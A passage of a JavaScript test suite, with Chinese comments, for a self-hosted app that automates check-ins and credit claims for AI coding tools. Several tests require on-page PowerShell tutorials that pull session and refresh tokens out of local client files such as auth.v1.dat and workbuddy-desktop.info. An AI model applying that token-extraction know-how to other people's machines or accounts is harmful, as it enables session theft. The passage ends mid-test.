    // 注意 base64 是 4 字符出 3 字节：要拿满 24 字节得切 32 个字符（切 24 字符只有 18 字节）。
    const head = Buffer.from(b64.slice(0, 32), "base64");
    assert.equal(head.length, 24, `base64 头部不够长：${head.length} 字节`);
    assert.deepEqual([...head.slice(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a],
      `${id} 的 PNG 签名不对，说明 base64 被截断或串了`);
    assert.equal(head.readUInt32BE(16), 64, `${id} 宽度该是 64`);
    assert.equal(head.readUInt32BE(20), 64, `${id} 高度该是 64`);
  }

  // 每家都要有图标，且体积不许爆炸 —— 图标是**每个页面**都要付的，
  // 256×256 的原图会让每页胖 50 KB（qoder 那张 base64 实测就有 50 KB）。
  // 豆包是官方位图头像（不是扁平原生图标）：10 色会糊成色块，64 色仍有调色板痕迹，
  // 按要求上 RGBA 真彩后单图 11838 字符，故单个上限 8K→13K、总预算 21.4K→31K。
  // 第 6 家 MiniMax 的官方图是黑底红粉渐变波形，去黑底转 RGBA 真彩后 5290 字符，
  // 总预算 31K→37K。
  for (const tool of TOOLS) {
    assert.ok(ICONS[tool.id], `${tool.name} 没有图标`);
    assert.ok(ICONS[tool.id].length < 13000, `${tool.name} 的图标 base64 有 ${ICONS[tool.id].length} 字符，太大了`);
  }
  const total = Object.values(ICONS).reduce((s, x) => s + x.length, 0);
  assert.ok(total < 37000, `六个图标合计 ${total} 字符，超出预算`);

  // 没登记图标的工具回落到空串而不是破图（图标是可选字段，加新工具不必急着配图）
  assert.equal(iconImg({ id: "nope" }), "");

  // 真的渲染出来了：首页卡片与工具页都要有 <img>
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  const home = await authed("/", env);
  for (const tool of visibleTools()) {
    assert.ok(home.text.includes(ICONS[tool.id]), `${tool.name} 的图标没渲染到首页`);
  }
  // hidden 的工具连图标也不该在首页露出（图标仍在 ICONS 里、预算照算）
  for (const tool of TOOLS.filter((t) => t.hidden)) {
    assert.ok(!home.text.includes(ICONS[tool.id]), `hidden 工具「${tool.name}」的图标不该渲染到首页`);
  }
  assert.match(home.text, /<img class="ico" src="data:image\/png;base64,/, "首页该有图标的 img 标签");
  const help = await authed("/help", env);
  assert.ok(help.text.includes('class="ico"'), "说明页的工具清单也该带图标");
  const page = await authed("/tool/qoder", env);
  assert.ok(page.text.includes('class="ico"'), "工具页该带图标");
});

test("[favicon] 无口令可取，但安全头必须与全站一致（cache-control 除外）", async () => {
  // 这条路径**故意**绕过口令闸：浏览器请求图标不会带 ?pwd=，被拦了就永远显示默认图标。
  // 于是它成了全站唯一一条"无凭据即可取"的路径 —— 正因如此，安全头一个都不能少。
  const env = envFor(fakeKv());
  // 从真实页面响应里取安全头，而不是抄一份常量 —— 抄的那份会跟着页面改动而腐烂。
  const htmlPage = await authed("/", env);
  const res = await hit("/favicon.png", { env });          // 注意：没带 pwd
  assert.equal(res.status, 200);
  assert.equal(res.headers.get("content-type"), "image/png");

  // 1) 真的解出字节（base64 写错的话这里会是空 body，而状态码照样 200）。
  //    比对方式要注意：hit() 走的是 response.text()，二进制里的非法 UTF-8 字节会被
  //    替换成 U+FFFD，所以拿 body 长度去比原始字节数必然不等 —— 只能比"同样解码一次"的结果。
  const bytes = Uint8Array.from(atob(FAVICON_B64), (c) => c.charCodeAt(0));
  assert.deepEqual([...bytes.slice(0, 4)], [0x89, 0x50, 0x4e, 0x47], "PNG 签名不对");
  assert.equal(bytes.length, atob(FAVICON_B64).length, "base64 解码长度与编码长度不符");
  assert.equal(res.text.length, new TextDecoder().decode(bytes).length,
    `响应体长度 ${res.text.length} 与 base64 解码后按 UTF-8 读的长度不符`);

  // 2) 安全头与页面一致。漏掉的头不会报错，只是静默失效 ——
  //    所以这里逐条比对，而不是只看"有没有"。
  for (const name of ["x-content-type-options", "referrer-policy", "x-frame-options", "content-security-policy"]) {
    assert.equal(res.headers.get(name), htmlPage.headers.get(name), `favicon 缺/错了安全头 ${name}`);
  }
  // 3) 但 cache-control 必须换成 public：图标是不变的静态资源，
  //    页面正文那条 no-store 是给「每次都拿最新」的 HTML 用的，套到图标上会让浏览器每次重下。
  assert.equal(res.headers.get("cache-control"), "public, max-age=86400");
  assert.equal(htmlPage.headers.get("cache-control"), "no-store", "页面正文仍应是 no-store");

  // 4) 页面 head 里要真的引用它，否则图标文件在但没人请求
  assert.match(htmlPage.text, /<link rel="icon" type="image\/png" href="\/favicon\.png">/,
    "页面 head 该引用 /favicon.png");
  // 5) 其余路径不许被这条规则放过：带错口令照旧 401
  assert.equal((await hit("/", { env })).status, 401, "首页仍必须过口令闸");
});

// 说明页工具清单里图标要与名字同行：.kv .k 必须是 flex 容器，
// 否则 .ico（display:block，那样它不占基线下的空隙）会成块级元素竖在文字上方。
test("说明页工具清单里图标排在名字左边（.kv .k 带图标时显式 flex）", async () => {
  const env = envFor(fakeKv());
  const page = await authed("/help", env);
  const css = page.text.match(/<style>([\s\S]*?)<\/style>/)[1];

  assert.match(css, /\.kv \.k:has\(\.ico\)\{[^}]*display:flex/,
    "带图标的 .kv .k 没有显式 flex，图标会竖在名字上方");
  assert.match(css, /\.kv \.k:has\(\.ico\)\{[^}]*align-items:center/,
    "图标与名字没有垂直居中对齐");
  // 只在带图标时套 flex：状态词汇表那一列 .k 里是徽章，不能被这条规则影响排版
  assert.match(css, /\.kv \.k:has\(\.ico\)\{[^}]*\}\s*\.field\{/, "这条规则必须只作用于带图标的 .k");

  // 结构上：图标与名字必须同在一个 .k 里，否则 flex 也救不了
  assert.match(page.text, /<span class="k"><img class="ico"[^>]*>(Qoder|Trae|WorkBuddy)<\/span>/,
    "说明页的工具名与图标不在同一个 .k 里");
});

test("[三家的参数获取教程在「新增账号」页上，且步骤完整", async () => {
  // 教程内容挪自三个旧 Worker 的 README（客户端取值那一套），不是 F12 抓包。
  // 这条守三件事：三家都有教程、步骤带序号、PowerShell 代码块完整。
  const env = envFor(fakeKv());
  for (const tool of TOOLS) {
    const page = await authed(`/account/new?tool=${tool.id}`, env);
    assert.equal(page.status, 200, `${tool.name} 的新增页打不开`);
    assert.match(page.text, /class="tutbox"/, `${tool.name} 的新增页没有教程块`);
    // 步骤序号从 1 连续排下去
    const nums = [...page.text.matchAll(/class="tut-n">(\d+)</g)].map((m) => Number(m[1]));
    assert.ok(nums.length >= 3, `${tool.name} 的教程只有 ${nums.length} 步，太少：${JSON.stringify(nums)}`);
    assert.deepEqual(nums, nums.map((_, i) => i + 1), `${tool.name} 的步骤序号不连续：${JSON.stringify(nums)}`);
    // 代码块数量按各家设计走：Qoder 是"一整段复制粘贴"（1 块），
    // Trae 分散在取设备号 / 开登录页 / 解析回调（3 块），WorkBuddy 两步两块。
    // 所以断的是"代码块非空"，不是块数 —— 硬要求 >= 2 会把 Qoder 那种正确形态判红。
    const blocks = [...page.text.matchAll(/<pre class="tut-c">([\s\S]*?)<\/pre>/g)].map((m) => m[1]);
    assert.ok(blocks.length >= 1, `${tool.name} 的教程没有代码块`);
    const total = blocks.reduce((sum, b) => sum + b.trim().length, 0);
    assert.ok(total > 200, `${tool.name} 的教程代码块加起来只有 ${total} 字符，太少了`);
    // 最大的一块要够长 —— 一段能抳出凭据的脚本不会只有几行
    assert.ok(Math.max(...blocks.map((b) => b.length)) > 300,
      `${tool.name} 最长的一段脚本只有 ${Math.max(...blocks.map((b) => b.length))} 字符，抳不出东西的教程比没有更坏`);
  }
});

// 有 default 的字段（Trae 的 ClientID / 客户端版本、Qoder 的 Cosy-ClientType）
// 界面上标着必填却给一个空框：用户会以为漏填了，去别处抄一个可能已过期的版本号。
// 契约是"留空即用默认值" —— 服务端回落 + 界面预填，两边都要在。
test("[有默认值的字段：界面预填且留空提交不报错]", async () => {
  const withDefault = [];
  for (const tool of TOOLS) {
    for (const f of [...tool.config || [], ...tool.creds]) {
      if (f.default !== undefined) withDefault.push({ tool, field: f });
    }
  }
  assert.ok(withDefault.length >= 1, `期望至少一处声明了 default，实际 ${withDefault.length}`);

  const env = envFor(fakeKv());
  for (const { tool, field } of withDefault) {
    const page = await authed(`/tool/${tool.id}/settings`, env);
    assert.equal(page.status, 200, `${tool.name} 的配置页打不开`);
    // 预填：输入框的 value 要等于默认值。select 的默认值是「选中态」而不是 value 属性，
    // 两种控件分开查 —— 只查 input 会让"select 带默认值"变成没人验证的活代码。
    const input = field.type === "select"
      ? page.text.match(new RegExp(`<select[^>]*id="f-${field.key}"[\\s\\S]*?<option value="${String(field.default)}" selected`))
      : (page.text.match(new RegExp(`id="f-${field.key}"[^>]*value="([^"]*)"`))
        || page.text.match(new RegExp(`value="([^"]*)"[^>]*id="f-${field.key}"`)));
    assert.ok(input, `${tool.name} 的「${field.label}」没有渲染成输入框`);
    const shown = field.type === "select" ? String(field.default) : input[1];
    assert.equal(shown, String(field.default),
      `${tool.name} 的「${field.label}」没预填默认值（框里是空的，用户会以为要自己填）`);
    // help 要说清"通常不用动"，否则预填了用户也不敢确定
    assert.match(page.text, /已预填|不用动/, `${tool.name} 的「${field.label}」没说清可以不动`);
  }

  // 留空提交：走服务端校验，不该报必填
  for (const { tool, field } of withDefault) {
    const fields = [...tool.config || [], ...tool.creds];
    const form = { get: (k) => (k === field.key ? "" : "x-some-secret-value") };
    const { values, errors } = coerceFields(fields, form, { editing: true });
    assert.equal(errors[field.key], undefined, `「${field.label}」留空却被报必填：${errors[field.key] || ""}`);
    // select 的留空语义与文本字段不同：编辑时留空 = 保持原值（accounts.js 里写明的那条），
    // 不回落到 default。拿文本字段的规则去套它，会把"保持原值"测成 bug。
    if (field.type === "select") {
      assert.equal(values[field.key], undefined, `「${field.label}」编辑留空应保持原值，而不是回落到默认值`);
      continue;
    }
    // 可选字段（豆包的「活动组代码」）留空 = 清空，不写默认值；
    // 执行侧对空值有 `|| 默认值` 的兜底，所以"不保存也能跑"仍然成立。
    if (!field.required) {
      assert.equal(values[field.key], "", `「${field.label}」是可选字段，留空应清空而不是写默认值`);
      continue;
    }
    assert.equal(String(values[field.key]), String(field.default), `留空后没有回落到默认值`);
  }
});

// 表格第一列写的是「平台内部的头名」（x-device-id / COSY_* / Authorization: Bearer），
// 而表单里那一栏叫「Aha 设备号」「Cosy-ClientType」「Access Token」。
// 用户按头名去找字段找不到，会以为少填了一项 —— 教程与表单对不上，比没有教程更容易让人误操作。
test("[教程的字段表用表单里能看到的名字，不用平台内部的头名", () => {
  // 字段名可能来自 creds（账号表单）或 config（工具配置，两处合起来才是用户要填的栏位）
  for (const tool of TOOLS) {
    const t = TUTORIALS[tool.id];
    if (!t || !t.fields) continue;
    const fieldNames = [...tool.creds, ...(tool.config || [])].map((f) => f.label);
    const bad = [];
    for (const [col] of t.fields) {
      // 去掉 markdown 记号后，要么就是某个栏位名，要么明确标成"不用填"
      const clean = col.replace(/\*\*/g, "").replace(/`/g, "").trim();
      if (clean.startsWith("（不用填）")) continue;
      if (!fieldNames.includes(clean)) bad.push(clean);
    }
    assert.deepEqual(bad, [], `${tool.name} 教程表格里这些名字在表单里找不到：${bad.join("、")}（表单只有：${fieldNames.join("、")}）`);
  }
});

test("[教程里 PowerShell 脚本能真的抳出对应的凭据字段", async () => {
  // 这是本条最关键的地方：教程里的脚本是**真的会被人复制去跑**的，
  // 抳不出东西的教程比没有教程更坏（人会以为是自己弄错了）。
  // 所以这里不只检查"有代码块"，而是检查每段脚本里出现了本工具真实要用的那个值。
  const expect = {
    qoder: [/runtime-info\.exe/, /auth\.v1\.dat/, /machineToken/, /refreshToken/],
    trae: [/iCubeAuthInfo/, /icube-dc/, /userJwt/, /refreshToken/, /UnescapeDataString/],
    workbuddy: [/send-sms/, /login\/token/, /sms_code/, /accessToken/, /refreshToken/],
    "69yun": [/auth\/login/, /passwd/, /remember_me/, /ret -eq 1/],
  };
  for (const [id, patterns] of Object.entries(expect)) {
    const t = TUTORIALS[id];
    assert.ok(t, `${id} 没有教程`);
    const body = JSON.stringify(t.steps);
    for (const re of patterns) {
      assert.match(body, re, `${id} 的教程里找不到 ${re} —— 脚本抳不出这个值`);
    }
  }
});

// WorkBuddy 教程写的是两条独立的取法：旧桌面端（.info 未加密）可以直接从文件里
// 取到两个令牌，新桌面端才必须走短信 —— 短信接口跟任何本机文件都没有因果关系，
// 不能混在一句话里说。这条守住两件事：旧版路径真的写在教程里，且不再拿别的工具的
// 文件名来解释（Qoder 那份 auth.v1.dat 与 WorkBuddy 毫无关系，提它只会让人串台）。
test("[WorkBuddy] 教程有旧版 .info 取法，且不拿 Qoder 的文件名来解释", async () => {
  const t = TUTORIALS.workbuddy;
  const body = JSON.stringify(t);

  // 旧版路径：文件路径 + 两个字段名 + 解析命令，缺一个就抳不出来。
  // body 是 JSON.stringify 过的，反斜杠已倍增，所以模式里要写四个。
  assert.match(body, /CodeBuddyExtension\\\\Data\\\\Public\\\\auth\\\\workbuddy-desktop\.info/,
    "教程里该给出旧版凭据文件的真实路径");
  assert.match(body, /ConvertFrom-Json/, "该教用户把它当 JSON 解析");
  assert.match(body, /\$j\.accessToken/, "该从解析结果里取 accessToken");
  assert.match(body, /\$j\.refreshToken/, "该从解析结果里取 refreshToken");

  // 短信那条路仍然要在（新版客户端只能这么走）
  assert.match(body, /send-sms/, "新版客户端的短信登录路径不能被删掉");

  // 不许提 Qoder 的 auth.v1.dat，也不许解释两份文件的关系
  assert.doesNotMatch(body, /auth\.v1\.dat/, "这是 Qoder 的文件，与 WorkBuddy 无关");
  assert.doesNotMatch(body, /串台|不是一份东西|同名/,
    "三份教程各自独立，跨工具互相指路只会让人串台");
});

test("[Trae 教程的解析脚本与服务端 parseCallbackUrl 同语义", async () => {
  // 服务端（trae-cf-checkin/worker.js 的 parseCallbackUrl）与教程里的 PowerShell
  // 必须解出**同一个** refreshToken。两边不一致 = 用户按教程拿到的是错的串。
  // 那个坑很具体：searchParams.get() 会把字面量 '+' 解成空格，
  // 令牌里含 '+' 就会被悄悄破坏 —— 所以两边都只用一次 %XX 解码。
  const cb = "http://127.0.0.1:18080/authorize?userJwt=%7B%22Token%22%3A%22JWT.VALUE%22%2C%22RefreshToken%22%3A%22RT%2BPLUS%22%7D&userInfo=%7B%22UserID%22%3A123456%7D";
  const raw = cb.slice(cb.indexOf("?") + 1);
  // 复刻教程里 Q 函数的语义：正则取值 + 一次 UnescapeDataString
  const q = (name) => {
    const m = raw.match(new RegExp(`(?:^|&)${name}=([^&]*)`));
    return m ? decodeURIComponent(m[1]) : "";
  };
  const jwt = JSON.parse(q("userJwt"));
  assert.equal(jwt.Token, "JWT.VALUE");
  assert.equal(jwt.RefreshToken, "RT+PLUS", "令牌里的 '+' 被解成了空格 —— 上游给的就是带加号的串");
  assert.equal(JSON.parse(q("userInfo")).UserID, 123456);
  // 教程里 Q 函数的正则必须真的能匹配上（少一个转义就会静默返回空串）
  assert.match(raw, /(?:^|&)userJwt=([^&]*)/);
  assert.match(raw, /(?:^|&)userInfo=([^&]*)/);
});

test("[Trae 教程里那行正则本身能匹配（抠出发布文本实测，非重抄）", () => {
  // 上一条是在测试里**重抄**一份服务端语义；这条反过来：把教程源码里真正发给用户的那行
  // 正则抠出来编译成 JS RegExp 跑一遍。抄一份的测法有个盲区——教程里的正则
  // 被人改坏了（少了转义、$ 拼错、锚点写错），重抄的那份照样通过。
  // 教程是**会被真人复制去跑**的东西，抳不出值比没有教程更坏，所以必须咬住发布文本。
  const code = TUTORIALS.trae.steps[2].code;
  const line = code.split("\n").find((l) => l.includes("[regex]::Match($raw"));
  assert.ok(line, "Trae 教程第 3 步里找不到 Q 函数的正则那一行");
  // 抠出模式串：那一行里恰好有一对引号（单引号或双引号都行），内容就是要编译的正则
  const lit = line.match(/["']([^"']*)["']/);
  assert.ok(lit, `无法从教程那一行抠出正则字面量：${line.trim()}`);
  // (?:^|&)$n= 里的 $n 是 PowerShell 变量插值，编译前替成真实参数名
  const src = lit[1].replace("$n", "userJwt");
  assert.ok(src.startsWith("(?:^|&)"), `抠出来的不是那条正则：${src}`);
  const re = new RegExp(src);

  // 真实回调串：userJwt 后面还跟着别的参数，锚点写错就会只匹配到第一个
  const raw = "userInfo=%7B%22UserID%22%3A123456%7D&userJwt=%7B%22Token%22%3A%22JWT.VALUE%22%7D&refreshToken=RT.PLAIN";
  const m = re.exec(raw);
  assert.ok(m, `教程的正则 ${src} 匹配不上真实回调串`);
  assert.equal(decodeURIComponent(m[1]), '{"Token":"JWT.VALUE"}');
  // '+' 不能被解成空格：令牌里含加号时会被悄悄破坏（服务端 rawParam 同此）
  const plus = "userJwt=AAA%2BBB";
  assert.equal(decodeURIComponent(re.exec(plus)[1]), "AAA+BB");
});

// 这是全站唯一一处"页面上有个按钮能打开外部站点"的地方，而它坏过一整次：
// 教程原来写的是 api.trae.cn/ide/v1/auth/authorize（404），参数也是从签到接口那套
// 版本号抄的（plugin_version 写成 0.1.43，还少了 x_device_id / x_machine_id）。
// 症状是"第 1 步就打不开"，后面两步根本走不到，所以三条都钉住：域名路径、参数集、每次现生成。
const TRAE_LINK_RE = /<a class="btn pri" href="([^"]+)" target="_blank" rel="noopener noreferrer">([^<]*)<\/a>/;

test("[Trae 教程] 第 1 步是打开登录页的按钮：链接指向登录页、参数齐、每次渲染换新的", () => {
  const html = renderTutorial({ id: "trae" });
  const m = html.match(TRAE_LINK_RE);
  assert.ok(m, "第 1 步没渲染出「打开登录页」按钮");
  const href = m[1].replace(/&amp;/g, "&");
  const url = new URL(href);
  const q = url.searchParams;
  assert.equal(`${url.origin}${url.pathname}`, "https://www.trae.cn/authorization",
    "登录页是 www.trae.cn/authorization；api.trae.cn 上那个 /ide/v1/auth/authorize 是 404");
  assert.ok(!html.includes("api.trae.cn"), "教程里不该再出现 api.trae.cn 的登录链接");

  // 取值来自 2026-10 真实抓包。client_id 这一头不是孤立的：它必须与 trae/api.js 换票时
  // 报的 ClientID 同源 —— 登录页签出的票属于哪个 app，换票就得报哪个 app。
  // 两边各改各的，症状是几天后才出现、且只表现为 login_required，所以在这里钉死。
  for (const [key, want] of Object.entries({
    login_version: "1", auth_from: "trae", login_channel: "native_ide",
    plugin_version: "2.3.87416", auth_type: "local", client_id: "ono9krqynydwx5",
    redirect: "0", x_device_brand: "PC", x_device_type: "windows", x_os_version: "Windows 11 Pro",
    x_app_version: "3.3.104", x_app_type: "stable", channel_name: "common",
  })) assert.equal(q.get(key), want, `登录链接的 ${key} 与登录页要的不一致`);
  // 带空格的值必须编成 %20，不能是 `+`，也不能是裸空格（那会把后面所有参数截断）。
  // 为什么 `+` 不行：登录页读参数只做一次 %XX 解码、不把 `+` 当空格 —— 浏览器实测
  // `Windows+11+Pro` 被它原样带进 redirect_url 变成了 Windows%2B11%2BPro。
  assert.ok(href.includes("x_os_version=Windows%2011%20Pro"), "带空格的值没按 %20 编码");
  assert.ok(!href.includes("+"), "登录链接里出现了 `+` —— 登录页不会把它解成空格");
  assert.ok(!/ /.test(href), "登录链接里出现了未编码的空格");
  assert.equal(q.get("client_id"), traeApi.CLIENT_ID,
    "登录链接的 client_id 与换票端的 CLIENT_ID 不同源 —— 签出来的票会换不了票");
  // 回调地址整串编码传，且必须过登录页自己那条正则（https / localhost 都会被拒成「登录失败」）
  assert.equal(q.get("auth_callback_url"), "http://127.0.0.1:18080/authorize");
  assert.match(q.get("auth_callback_url"), /^http:\/\/127\.0\.0\.1:(\d+)\/authorize$/);
  assert.equal(q.get("device_id"), q.get("x_device_id"), "device_id 与 x_device_id 该是同一个串");
  assert.equal(q.get("machine_id"), q.get("x_machine_id"), "machine_id 与 x_machine_id 该是同一个串");
  // PKCE 那两个参数一旦加进来，登录页就改走授权码分支，回调里不再有 userJwt / refreshToken
  assert.ok(!q.has("code_challenge") && !q.has("code_challenge_method"),
    "不许带 code_challenge —— 我们没有 code_verifier");

  // 三个随机串每次渲染现生成：固定成一个串，等于把同一份登录会话标识复用给所有使用者
  const again = new URL(renderTutorial({ id: "trae" }).match(TRAE_LINK_RE)[1].replace(/&amp;/g, "&"));
  assert.match(q.get("machine_id"), /^[0-9a-f]{64}$/, "machine_id 该是 64 位十六进制（抓包形状）");
  assert.match(q.get("device_id"), /^\d{16}$/, "device_id 该是 16 位数字（抓包形状）");
  assert.match(q.get("login_trace_id"), /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/,
    "login_trace_id 该是 UUID（抓包形状）");
  assert.notEqual(q.get("login_trace_id"), again.searchParams.get("login_trace_id"), "login_trace_id 没换");
  assert.notEqual(q.get("machine_id"), again.searchParams.get("machine_id"), "machine_id 没换");
  assert.match(m[2], /登录/, "按钮文案要说明它打开的是登录页");
});

test("[Trae 教程] 登录按钮真的渲进新增账号页（数据对了不等于用户看得见）", async () => {
  const env = envFor(fakeKv());
  const page = await authed("/account/new?tool=trae", env);
  assert.equal(page.status, 200, "Trae 新增账号页打不开");
  assert.match(page.text, TRAE_LINK_RE, "新增账号页上没有打开登录页的按钮");
  assert.ok(page.text.includes("www.trae.cn/authorization"), "按钮指的不是 Trae 登录页");
  // 内联事件由下面那条「教程块不引入脚本」统一守，这里不重复
});

// 代码块有 max-height:340px（约 17 行）会滚动，而用户打开这段脚本要做的第一件事
// 就是改 $cb 那行 —— 它一旦沉到中间，页面上根本看不到"要往哪儿粘"。
// 次序换过一次（原来取设备号在前、粘贴位在第 17 行），这条守住别再换回去。
test("[Trae 教程] 第 3 步的粘贴位在前几行，注释编号与执行次序一致", () => {
  const step = TUTORIALS.trae.steps[2];
  const lines = step.code.split("\n");
  const at = lines.findIndex((l) => l.startsWith('$cb = "粘贴'));
  assert.ok(at >= 0, "第 3 步里找不到 $cb 的粘贴占位行");
  assert.ok(at <= 4, `$cb 粘贴位在第 ${at + 1} 行，折叠线以上看不到`);
  assert.match(step.title, /解析令牌.*设备号/, "步骤标题的次序要与脚本内部一致");
  assert.match(step.body, /先.*解析.*令牌/, "步骤说明的次序要与脚本内部一致");
  const dev = lines.findIndex((l) => l.startsWith("# 2. 从本地客户端"));
  assert.ok(dev > at, "注释里的 #1/#2 次序与脚本实际执行次序不一致");
});

test("[教程块不引入脚本，也不含访问口令以外的敏感内容", async () => {
  const env = envFor(fakeKv());
  await createAccount(env, envFor(fakeKv()));
  for (const tool of TOOLS) {
    const page = await authed(`/account/new?tool=${tool.id}`, env);
    // 整站零 JS 的约定不能被教程破掉
    const box = page.text.slice(page.text.indexOf('class="tutbox"'));
    assert.ok(!/<script[\s>]/i.test(box), `${tool.name} 的教程里混进了 <script>`);
    assert.ok(!/\son\w+\s*=/i.test(box), `${tool.name} 的教程里混进了内联事件属性`);
    // 教程里不该出现任何形似真实凭据的长串
    assert.ok(!box.includes(SECRET_VALUE), `${tool.name} 的教程里混进了凭据`);
  }
  // 口令只允许出现在 HTML **属性**里（href / value），绝不出现在可见文本 ——
  // 这是全站约定（见项目规范），教程也不例外。断言要按"剥掉标签与属性值之后
  // 还剩不剩得到口令"来判，而不是简单地"页面里有没有这个串"：
  // 每个链接都带 ?pwd= 是设计如此。
  const page = await authed("/account/new?tool=qoder", env);
  const visible = page.text
    .replace(/<[^>]+>/g, " ")            // 去掉整个标签（含属性值）
    .replace(/&[a-z]+;/g, " ");          // 实体也算标签外
  assert.ok(!visible.includes(PASSWORD),
    `口令出现在了可见文本里：${visible.slice(Math.max(0, visible.indexOf(PASSWORD) - 60), visible.indexOf(PASSWORD) + 40)}`);
  // 但它必须在链接与 hidden input 里 —— 否则点一次链接就 401
  assert.ok(page.text.includes(`?pwd=${encodeURIComponent(PASSWORD)}`), "导航链接该带口令");
  assert.ok(page.text.includes(`name="pwd" value="${PASSWORD}"`), "表单该带隐藏的口令字段");
});

test("[工具配置页也带教程（Qoder 的设备标识在 config 里）", async () => {
  // Qoder 的 Cosy-* 是工具级配置、不在账号表单上，所以教程必须同时出现在配置页 ——
  // 否则用户照着新增页的教程做，会找不到地方填那 8 个值。
  const env = envFor(fakeKv());
  for (const tool of TOOLS) {
    const page = await authed(`/tool/${tool.id}/settings`, env);
    assert.equal(page.status, 200, `${tool.name} 的配置页打不开`);
    const has = /class="tutbox"/.test(page.text);
    assert.equal(has, Boolean(TUTORIALS[tool.id]), `${tool.name} 配置页的教程有无与数据不符`);
  }
});

test("[没有教程的工具不渲染空壳", async () => {
  // 夹具没有教程。渲染出一个空盒子就是"界面层不认识具体工具"被破掉的形态：
  // 界面该由"有没有数据"决定，而不是由"是不是第几个工具"决定。
  assert.equal(renderTutorial({ id: "nope" }), "");
  assert.equal(renderTutorial(FIXTURE), "");
});

// ═══════════ 请求记录（trace）═══════════
//
// 每一步的上游交互（请求原文 + 响应原文）记在独立的 v1:trace: 键里：
// 列表页只 list v1:run: 前缀，天然读不到它 —— 所以列表页的成本一分不涨。
// 这条不变量在下面用两个方向都钉住：「run 键里不出现响应体」和「列表页的读数不涨」。

const TRACE_TOOL = (steps) => ({
  id: "traceable", name: "traceable", order: 1, summary: "", config: [],
  creds: [
    { key: "seatId", label: "席位", required: true },
    { key: "apiKey", label: "密钥", required: true, secret: true },
  ],
  schedule: { resetHour: 0, notBeforeHour: 0, minIntervalSec: 1800, maxDaily: 10, backoff: [5, 15] },
  hosts: ["stub.test"], uidOf: (ctx) => String(ctx.values.seatId || "").trim(),
  steps,
});

test("[trace] 每一步的原始请求与响应都进独立键，凭据掩掉，run 键里一个字都不出现", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const tool = TRACE_TOOL([{
    id: "claim", label: "领取", cost: 4,
    async run(ctx) {
      const res = await ctx.fetch("https://stub.test/api/claim", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: "Bearer eyJhbGciOiJmYWtlLnp6" },
        body: JSON.stringify({ code: "C1" }),
      });
      const payload = await res.json();
      return { status: "claimed", message: `领到 ${payload.credit}`, credits: payload.credit || 0 };
    },
  }]);
  kv.store.set("v1:tool:traceable", JSON.stringify({}));
  kv.store.set("v1:acct:traceable:S1", JSON.stringify({
    label: "t", cred: { seatId: "S1", apiKey: "SECRETVALUE" }, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:traceable", JSON.stringify({ day: null, entries: {} }));
  const stub = stubUpstream({ "POST /api/claim": { payload: { ok: true, credit: 12, echo: "SECRETVALUE" } } });
  try {
    await tickWith(kv, [tool]);

    const traceKeys = [...kv.store.keys()].filter((k) => k.startsWith("v1:trace:"));
    assert.equal(traceKeys.length, 1, `请求记录该有一个独立键，实际 ${traceKeys.length}`);
    const payload = JSON.parse(kv.store.get(traceKeys[0]));
    const call = payload.steps[0].calls[0];
    assert.equal(call.method, "POST");
    assert.equal(call.url, "https://stub.test/api/claim");
    assert.equal(call.reqBody, JSON.stringify({ code: "C1" }), "请求体要原样");
    assert.equal(call.reqHeaders.Authorization, "Bearer ***", "授权头要掩掉");
    assert.equal(call.reqHeaders["Content-Type"], "application/json", "非敏感请求头要保留");
    assert.ok(!JSON.stringify(call.reqHeaders).includes("eyJhbGciOiJmYWtl"), "请求头里不该有原文票");
    assert.ok((call.resBody || "").includes('"credit":12'), "响应体要原样");
    assert.ok(!(call.resBody || "").includes("SECRETVALUE"), "响应里回显的凭据值必须被洗掉");
    assert.ok(!traceKeys.some((k) => (kv.store.get(k) || "").includes("SECRETVALUE")), "trace 键里不能有凭据");

    // 成本不变量：run 键里不出现上游 URL 与响应体（它们只住在独立的 trace 键里）
    const runKey = [...kv.store.keys()].find((k) => k.startsWith("v1:run:traceable:"));
    const runBody = kv.store.get(runKey) || "";
    assert.ok(!runBody.includes("stub.test"), "run 键里不该出现上游 URL");
    assert.ok(!runBody.includes('"resBody"'), "run 键里不该出现响应体");
    // 步骤记录带着 calls 计数，详情页的「看请求 (N)」不用为它多读一个键
    assert.equal(JSON.parse(runBody).steps[0].calls, 1);
    // run key 与 trace key 必须同构：traceKeyOf(runKey) 要能对上实际写入的 trace 键，
    // 否则详情页「看请求」点开为空（writeRunLog 取整到秒、writeTrace 用精确毫秒就会错位）。
    assert.equal(traceKeys[0], traceKeyOf(runKey), `run 键与 trace 键不同构：${traceKeys[0]} vs ${traceKeyOf(runKey)}`);
  } finally { stub.restore(); }
});

test("[审核P1-3b] 被轮换掉的旧串也不许进请求记录（trace 键）", async () => {
  // P1-3 只查了运行日志正文 / metadata / /api/tick 三个出口。请求记录是第四个：
  // writeTrace 曾在落盘时用 secretValuesOf(tool, account) **重算**脱敏集合，
  // 而那时 account.cred 已被 api.js 就地改写成新值 —— 旧串从集合里消失，
  // 于是它明文落进 v1:trace:（KV 存 30 天，详情页「看请求」点开就看得到）。
  // 内核在 runOneAccount 里辛苦维护的「旧值差集」必须随结果交到落盘那一步。
  const kv = fakeKv();
  const OLD = "OLD-TOKEN-abcdef123456";
  const NEW = "NEW-TOKEN-abcdef654321";
  const tool = TRACE_TOOL([{
    id: "claim", label: "领取", cost: 2,
    async run(ctx) {
      // 上游把"你刚才带来的那把票"原样回显（4xx 响应体的常见形态）
      const res = await ctx.fetch("https://stub.test/api/claim", {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${OLD}` },
        body: JSON.stringify({ token: OLD }),
      });
      const payload = await res.json();
      return { status: "claimed", message: `领到 ${payload.credit}`, credits: payload.credit || 0, cred: { apiKey: NEW } };
    },
  }]);
  kv.store.set("v1:tool:traceable", JSON.stringify({}));
  kv.store.set("v1:acct:traceable:S1", JSON.stringify({
    label: "t", cred: { seatId: "S1", apiKey: OLD }, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:traceable", JSON.stringify({ day: null, entries: {} }));
  const stub = stubUpstream({ "POST /api/claim": { payload: { ok: true, credit: 12, echo: OLD } } });
  try {
    await tickWith(kv, [tool]);
